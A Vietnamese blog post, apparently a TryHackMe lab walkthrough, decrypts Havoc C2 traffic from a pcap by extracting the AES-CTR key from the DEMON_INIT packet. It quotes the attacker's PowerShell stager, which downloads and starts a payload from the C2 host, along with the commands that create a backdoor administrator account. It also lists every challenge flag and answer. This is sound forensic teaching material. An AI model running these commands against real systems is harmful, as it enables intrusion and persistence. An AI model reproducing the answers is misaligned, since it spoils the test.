---
title: "Phân Tích & Giải Mã Lưu Lượng Havoc C2: Từ Wireshark Đến Trích Xuất Khóa AES-CTR"
date: 2026-10-22 07:00:00 +0700
categories: [Malware]
tags: [Havoc C2, WireShark, Network Security]
---

---

## 1. Tổng Quan Sự Cố (Executive Summary)

* **Đối tượng điều tra:** Tệp tin bắt gói mạng `traffic.pcapng` (Kích thước: 305,324 bytes).
* **Nạn nhân (Victim):** 
  * Địa chỉ IP: `10.0.2.38`
  * IPv6 Link-Local: `fe80::e134:1b0c:c8d5:3020%6`
  * Tên máy chủ: `WIN-9H86M71MBE9` (Windows Server 2019 Standard - Primary Domain Controller)
  * Tài khoản bị xâm phạm: `paco` (SID: `S-1-5-21-679395392-3966376528-1349639417-1103`)
* **Kẻ tấn công (Attacker / C2 Server):**
  * Địa chỉ IP: `10.0.2.37`
  * Cổng dịch vụ Staging / Delivery: `1337/TCP` (Python SimpleHTTP)
  * Cổng điều khiển Command & Control (C2): `80/TCP` (HTTP)
* **Framework C2 được sử dụng:** **Havoc C2 Framework** (Agent: *Demon x64*).

---

## 2. Chuỗi Tấn Công Chi Tiết (Attack Lifecycle & Timeline)

Quá trình tấn công diễn ra qua 5 giai đoạn liên tục được ghi lại trong tệp PCAP:

```
[10.0.2.37:1337]                                           [10.0.2.38 (paco)]
       |                                                           |
       |<--- GET /install.ps1 (Frame 4, 6) -----------------------|
       |---- 200 OK (install.ps1 payload) ------------------------>| (Tải dropper)
       |                                                           |
       |<--- GET /notepad.exe (Frame 14) --------------------------|
       |---- 200 OK (Havoc Demon implant) ------------------------>| (Lưu vào Downloads & Thực thi)
       |                                                           |
[10.0.2.37:80]                                                     |
       |<--- POST / DEMON_INIT (Frame 182) ------------------------| (Trao đổi AES Key & IV)
       |---- 200 OK ---------------------------------------------->|
       |                                                           |
       |---- Lệnh: whoami /all (Frame 235, 236) ------------------>| (Trinh sát đặc quyền)
       |<--- Output: SID & Token (Frame 239) ----------------------|
       |                                                           |
       |---- Lệnh: ipconfig & systeminfo (Frame 266, 301) -------->| (Khám phá mạng & OS)
       |<--- Output: IPv6 & System Info (Frame 274, 314) ----------|
       |                                                           |
       |---- Lệnh: net user administrato /add (Frame 378, 470) ---->| (Tạo backdoor persistence)
       |<--- Output: Success (Frame 386, 478) ---------------------|
       |                                                           |
       |---- Lệnh: dir & type clients.csv (Frame 542, 602) ------->| (Thu thập & đánh cắp dữ liệu)
       |<--- Output: Flag 2 & Credentials (Frame 550, 610) --------|
```

### 2.1. Giai đoạn 1: Lây nhiễm ban đầu (Initial Access & Stager Delivery)

* Nạn nhân thực thi một đoạn mã PowerShell để tải stager: `http://10.0.2.37:1337/install.ps1` (Frame 4, 6).
* Nội dung của `install.ps1`:
  ```powershell
  $aysXS8Hlhf = "http://10.0.2.37:1337/notepad.exe";
  $LA4rJgSPpx = "C:\Users\paco\Downloads\notepad.exe";
  Invoke-WebRequest -Uri $aysXS8Hlhf -OutFile $LA4rJgSPpx;
  $65lmAtnzW8 = New-Object System.Net.WebClient;
  $65lmAtnzW8.DownloadFile($aysXS8Hlhf, $LA4rJgSPpx);
  Start-Process -Filepath $LA4rJgSPpx
  ```
* Mã độc tải tệp nhị phân giả mạo `notepad.exe` (thực chất là Havoc Demon Agent 64-bit) về thư mục `C:\Users\paco\Downloads\` và kích hoạt tiến trình.

### 2.2. Giai đoạn 2: Thiết lập kênh C2 (C2 Check-in / Registration)

* Sau khi khởi chạy, `notepad.exe` kết nối đến máy chủ C2 `10.0.2.37:80` bằng phương thức HTTP `POST /`.
* Tại **Frame 182**, Agent gửi gói tin đăng ký **`DEMON_INIT`** chứa toàn bộ thông số phiên và khóa mật mã.

---

## 3. Phân Tích Chuyên Sâu: Cơ Chế Mật Mã Của Havoc C2

### 3.1. Làm sao xác định được Key và AES IV? Bằng cách nào biết chính xác vị trí?

Havoc C2 là framework mã nguồn mở. Mặc định, Demon agent sử dụng thuật toán đối xứng **AES-256 ở chế độ CTR (Counter Mode)** để bảo vệ kênh truyền. 

Để giải mã được dữ liệu, ta cần hiểu cấu trúc gói tin đăng ký (`DEMON_INIT`) tại **Frame 182**:

#### A. Dấu hiệu nhận biết (Signature / Magic Bytes)

Khi mở Frame 182 trong Wireshark (khung Packet Bytes):
* Ta bắt gặp chuỗi byte đặc trưng: `de ad be ef` (`0xDEADBEEF`).
* Đây là hằng số **Magic Value** mặc định của Havoc Demon dùng để phân biệt gói tin hợp lệ.

#### B. Đặc tả cấu trúc Header gói tin `DEMON_INIT` (Offset chi tiết)

Trong mã nguồn Havoc (`Demon.h` / `Command.c`), gói đăng ký đầu tiên có cấu trúc nhị phân như sau:

| Offset (Byte) | Độ dài (Bytes) | Tên trường | Giá trị thực tế trong Frame 182 | Ý nghĩa / Mô tả |
| :--- | :---: | :--- | :--- | :--- |
| `0x00 - 0x03` | 4 | **Size** | `00 00 01 13` | Kích thước toàn bộ gói tin (`0x113` = 275 bytes + 4 bytes prefix). |
| `0x04 - 0x07` | 4 | **Magic Value** | `de ad be ef` | Chữ ký nhận diện Havoc Demon (`0xDEADBEEF`). |
| `0x08 - 0x0B` | 4 | **Agent ID** | `0e 9f b7 d8` | Mã định danh duy nhất của Agent do server quản lý. |
| `0x0C - 0x0F` | 4 | **Command ID** | `00 00 00 63` | Mã lệnh `0x63` (hệ thập phân là **`99`** = `DEMON_INIT`). |
| `0x10 - 0x13` | 4 | **Memory / Req ID**| `00 00 00 00` | Flags hoặc request tracking ID. |
| `0x14 - 0x33` | **32** | **AES Key** | `94 6c f2 f6 5a c2 d2 b8 ... 10 ca` | **Khóa mã hóa đối xứng AES-256 (32 bytes = 256 bits).** |
| `0x34 - 0x43` | **16** | **AES IV** | `8c d0 0c 3e 34 92 90 56 ... d4 30` | **Vector khởi tạo / Giá trị khởi đầu của Counter (16 bytes = 128 bits).** |
| `0x44 trở đi` | Biến thiên | **Host Metadata** | `34 0c d2 bc ...` | Dữ liệu về máy nạn nhân (Hostname, Username, IP, Process ID,...). |

#### C. Giá trị khóa trích xuất được:

* **AES-256 Key (Hex Stream):**
  ```text
  946cf2f65ac2d2b868328a18dedcc296cc40fa28fab41a0c34dcc010984410ca
  ```
* **AES IV (Hex Stream):**
  ```text
  8cd00c3e349290565aaa5a8c3aacd430
  ```

---

### 3.2. Phần nào là dữ liệu bị mã hóa (Ciphertext)? Ở đâu trong các gói tin?

#### A. Chiều từ Client (Agent) gửi lên Server (Ví dụ: Frame 239, 274, 314, 550, 610)

Các gói tin phản hồi kết quả của Agent lên Server đều là HTTP POST request. Trong phần HTTP body:
* **20 byte đầu tiên:** Là Header không mã hóa của gói tin (gồm 4 bytes Size + 4 bytes Magic `DEADBEEF` + 4 bytes Agent ID + 4 bytes Command ID + 4 bytes Request ID).
* **Từ byte thứ 20 trở đi (Offset `0x14` tính từ đầu payload HTTP):** **Toàn bộ là Ciphertext (Dữ liệu bị mã hóa).**

> [!CAUTION]
> **Lưu ý cốt lõi khi giải mã bằng CyberChef:**
> Nếu đưa cả 20 byte header ban đầu vào thuật toán **AES-CTR**, bộ đếm (Counter) sẽ bị lệch đúng 20 bytes. Điều này làm cho luồng khóa (Keystream) bị trượt, dẫn đến toàn bộ nội dung phía sau biến thành ký tự rác. Do đó, **bắt buộc phải cắt bỏ 20 bytes header đầu tiên (tương đương 40 ký tự Hex đầu tiên)** trước khi đưa vào AES Decrypt.

#### B. Chiều từ Server gửi xuống Client (Ví dụ: Frame 266, 301, 333, 378, 470, 542, 602)

Trong HTTP 200 OK Response từ Server:
* **12 byte đầu tiên:** Là Header quản lý tác vụ (Job Header) của Server.
* **Từ byte thứ 12 trở đi:** Là Ciphertext chứa câu lệnh cần Agent thực thi.

---

## 4. Giải Quyết Chi Tiết Các Câu Hỏi Thử Thách (TryHackMe Answers)

Dưới đây là đáp án hoàn chỉnh cùng bằng chứng phân tích kỹ thuật trích xuất từ PCAP:

### Câu 1: What is the SID of the user that the attacker is executing everything under?

* **Đáp án:** `S-1-5-21-679395392-3966376528-1349639417-1103`
* **Vị trí bằng chứng:** **Frame 239** (Độ dài: 5,835 bytes).
* **Phân tích:** 
  Sau khi kết nối C2 thành công, Agent gửi trả kết quả của lệnh thu thập token (`whoami /all`). Cắt bỏ 40 ký tự hex đầu của Frame 239 và giải mã AES-CTR, ta thu được:
  ```text
  UserName                SID
  ====================== ====================================
  CLIENTSERVER\paco       S-1-5-21-679395392-3966376528-1349639417-1103
  ```

---

### Câu 2: What is the Link-local IPv6 Address of the server? Enter the answer exactly as you see it.

* **Đáp án:** `fe80::e134:1b0c:c8d5:3020%6`
* **Vị trí bằng chứng:** **Frame 274** (Độ dài: 434 bytes).
* **Phân tích:** 
  Server ra lệnh chạy `ipconfig` (tại Frame 266). Agent trả về kết quả tại Frame 274:
  ```text
  Ethernet adapter Ethernet:

     Connection-specific DNS Suffix  . : home
     Link-local IPv6 Address . . . . . : fe80::e134:1b0c:c8d5:3020%6
     IPv4 Address. . . . . . . . . . . : 10.0.2.38
     Subnet Mask . . . . . . . . . . . : 255.255.255.0
     Default Gateway . . . . . . . . . : 10.0.2.1
  ```

---

### Câu 3: The attacker printed a flag for us to see. What is that flag?

* **Đáp án:** `THM{HavOc_C2_DeCRypTing_is_Fun_Fun_FUN}`
* **Vị trí bằng chứng:** **Frame 341** (Độ dài: 147 bytes).
* **Phân tích:** 
  Tại Frame 333, C2 Server gửi lệnh: `cmd.exe /c echo THM{HavOc_C2_DeCRypTing_is_Fun_Fun_FUN}`. Agent phản hồi lại stdout trong Frame 341:
  ```text
  THM{HavOc_C2_DeCRypTing_is_Fun_Fun_FUN}
  ```

---

### Câu 4: The attacker added a new account as a persistence mechanism. What is the username and password of that account? Format is username:password

* **Đáp án:** `administrato:WfD3hz3AXZ4n`
* **Vị trí bằng chứng:** **Frame 378 & 470** (Lệnh từ Server), **Frame 386 & 478** (Kết quả từ Agent).
* **Phân tích:** 
  * Tại Frame 378, kẻ tấn công thực thi lệnh tạo người dùng ngụy trang:
    ```cmd
    cmd.exe /c net user administrato WfD3hz3AXZ4n /add
    ```
  * Tại Frame 470, kẻ tấn công leo quyền bằng cách thêm tài khoản này vào nhóm Quản trị viên:
    ```cmd
    cmd.exe /c net localgroup administrators administrato /add
    ```
  * Định dạng yêu cầu: `username:password` $\rightarrow$ `administrato:WfD3hz3AXZ4n`.

---

### Câu 5: The attacker found an important file on the server. What is the full path of that file?

* **Đáp án:** `C:\Users\paco\Desktop\Files\clients.csv`
* **Vị trí bằng chứng:** **Frame 572 & Frame 580**.
* **Phân tích:** 
  * Tại Frame 542, Server gửi lệnh duyệt desktop: `dir C:\Users\paco\Desktop\`. Frame 550 cho thấy tồn tại thư mục `Files`.
  * Tại Frame 572, Server tiếp tục gửi lệnh: `dir C:\Users\paco\Desktop\Files\`.
  * Tại Frame 580, Agent trả về danh sách tệp, phát hiện tệp dữ liệu nhạy cảm:
    ```text
    Directory of C:\Users\paco\Desktop\Files
    11/14/2023  08:14 PM               555 clients.csv
    ```

---

### Câu 6: What is the flag found inside the file from question 5?

* **Đáp án:** `THM{I_Can_SEE_ThE_fiL3_YoU_ToOk}`
* **Vị trí bằng chứng:** **Frame 602 & Frame 610**.
* **Phân tích:** 
  Tại Frame 602, kẻ tấn công đọc nội dung tệp bằng lệnh: `type C:\Users\paco\Desktop\Files\clients.csv`. Kết quả giải mã của Frame 610 chứa dữ liệu khách hàng và Flag:
  ```csv
  username,password,email
  jchristophle0,gH5#g..mL,acox0@clientserver.thm
  arother1,fT4&tf>i'c%4%,efishenden1@clientserver.thm
  mstitcher2,mB8#jDp*O$Tv}?,ograal2@clientserver.thm
  smcbayne3,cV3&uD9w.,rdeeble3@clientserver.thm
  afearby4,zO8.dugy9dq,mhartridge4@clientserver.thm
  jrowley5,"mE8#uZV48nU&Mc,5",wcumes5@clientserver.thm
  fbillitteri6,"kX7`\@4#+{a5,",asnalham6@clientserver.thm
  jpowers7,kK2/ix%2i8U6L$A,awarrack7@clientserver.thm
  cpattinson8,wX4\ZmomV78GBRa+,kstickels8@clientserver.thm
  wrait9,THM{I_Can_SEE_ThE_fiL3_YoU_ToOk},fgoodall9@clientserver.thm
  ```

---

## 5. Bảng Chỉ Số Xâm Phạm Toàn Diện (Indicators of Compromise - IOCs)

### 5.1. Network IOCs

| Chỉ số (Indicator) | Loại | Mục đích / Ngữ cảnh |
| :--- | :--- | :--- |
| `10.0.2.37:1337` | IP:Port | Máy chủ lưu trữ mã độc ban đầu (Staging Server / HTTP). |
| `10.0.2.37:80` | IP:Port | Máy chủ điều khiển Havoc C2 Listener (C2 Server). |
| `http://10.0.2.37:1337/install.ps1` | URL | URL tải tập lệnh PowerShell dropper. |
| `http://10.0.2.37:1337/notepad.exe` | URL | URL tải tệp thực thi Havoc Demon implant. |
| `WindowsPowerShell/5.1.17763.2931` | User-Agent | User-Agent tải stager qua PowerShell. |
| `Mozilla/5.0 (Windows NT 6.1; WOW64) ... Chrome/96.0.4664.110` | User-Agent | User-Agent giả mạo được cấu hình trong Havoc Demon. |

### 5.2. Host & File IOCs

| Tên tệp / Đối tượng | Đường dẫn lưu trữ | Kích thước | SHA-256 | MD5 |
| :--- | :--- | :---: | :--- | :--- |
| `install.ps1` | Vùng nhớ tạm / CLI | 291 B | `8487a7e5997615283e06b98364e0368394f09bfd6b72b87d1cd66a7f0b8b1462` | `bfe43adde46fd5ffe4b6292a1208c1eb` |
| `notepad.exe` (Demon) | `C:\Users\paco\Downloads\notepad.exe` | 95,744 B | `99784f28e4e95f044d97e402bbf58f369c7c37f49dc5bf48e6b2e706181db3b7` | `a13daa35fd7b873f87379a94b97168e2` |
| `clients.csv` | `C:\Users\paco\Desktop\Files\clients.csv` | 555 B | Dữ liệu mật bị rò rỉ (Exfiltrated data). | — |
| `traffic.pcapng` | Mẫu bắt gói mạng gốc | 305,324 B | `12fe9fa4cecc212eb6e9e1fe97d226f24e3489d5ad32b23cf11162b45bb0f4e6` | `b4fcc1235a47d1c4468fbd063b9ffc40` |

### 5.3. Identity & Persistence IOCs

| Đối tượng | Giá trị trích xuất | Ý nghĩa |
| :--- | :--- | :--- |
| **Tài khoản Backdoor** | `administrato` | Tài khoản giả mạo do kẻ tấn công tạo ra để duy trì quyền. |
| **Mật khẩu Backdoor** | `WfD3hz3AXZ4n` | Mật khẩu gán cho tài khoản backdoor. |
| **Nhóm đặc quyền** | `BUILTIN\Administrators` | Nhóm mà tài khoản `administrato` được thêm vào. |
| **Tài khoản nạn nhân** | `paco` | Tài khoản ban đầu bị chiếm quyền. |
| **SID nạn nhân** | `S-1-5-21-679395392-3966376528-1349639417-1103` | SID của tài khoản `paco`. |

### 5.4. MITRE ATT&CK Matrix Mapping

* **Reconnaissance:** T1595 (Active Scanning)
* **Execution:** T1059.001 (PowerShell), T1059.003 (Windows Command Shell)
* **Persistence:** T1136.001 (Create Account: Local Account)
* **Privilege Escalation:** T1078.003 (Local Accounts), T1098 (Account Manipulation)
* **Discovery:** 
  * T1033 (System Owner/User Discovery - `whoami`)
  * T1082 (System Information Discovery - `systeminfo`)
  * T1016 (System Network Configuration Discovery - `ipconfig`)
  * T1083 (File and Directory Discovery - `dir`)
* **Command and Control:** T1071.001 (Web Protocols: HTTP), T1573.001 (Symmetric Cryptography: AES-CTR)
* **Collection & Exfiltration:** T1005 (Data from Local System), T1041 (Exfiltration Over C2 Channel)

---

## 6. Phụ Lục: Script Python Tự Động Phân Tích & Giải Mã

Nếu cần tái hiện lại toàn bộ kết quả phân tích trên bất kỳ môi trường nào, sử dụng script Python sau (yêu cầu `scapy` và `pycryptodome`):

```python
import scapy.all as scapy
from Crypto.Cipher import AES
from Crypto.Util import Counter

def decrypt_mayhem_pcap(pcap_path):
    pkts = scapy.rdpcap(pcap_path)
    
    # 1. Trích xuất Key và IV từ gói DEMON_INIT (Frame 182)
    init_load = bytes(pkts[181][scapy.Raw].load)
    idx = init_load.find(b"\xde\xad\xbe\xef")
    body = init_load[idx-4:]
    aes_key = body[20:52]
    aes_iv = body[52:68]
    
    print(f"[+] Found AES Key: {aes_key.hex()}")
    print(f"[+] Found AES IV : {aes_iv.hex()}\n")
    
    # 2. Danh sách các frame cần giải mã
    target_frames = [239, 274, 314, 341, 386, 478, 550, 580, 610]
    
    for fnum in target_frames:
        p = pkts[fnum - 1]
        load = bytes(p[scapy.Raw].load)
        d_idx = load.find(b"\xde\xad\xbe\xef")
        
        # Cắt bỏ 20 byte header để lấy phần ciphertext
        ciphertext = load[d_idx + 16:]
        
        ctr = Counter.new(128, initial_value=int.from_bytes(aes_iv, byteorder="big"))
        cipher = AES.new(aes_key, AES.MODE_CTR, counter=ctr)
        decrypted = cipher.decrypt(ciphertext)
        
        print(f"=== Decrypted Content of Frame {fnum} ===")
        # Lọc in ra các ký tự văn bản đọc được
        text = "".join(chr(b) if 32 <= b <= 126 or b in (10, 13, 9) else "" for b in decrypted)
        print(text.strip())
        print("-" * 60)

if __name__ == "__main__":
    decrypt_mayhem_pcap("evidence-1700022726858/traffic.pcapng")
```
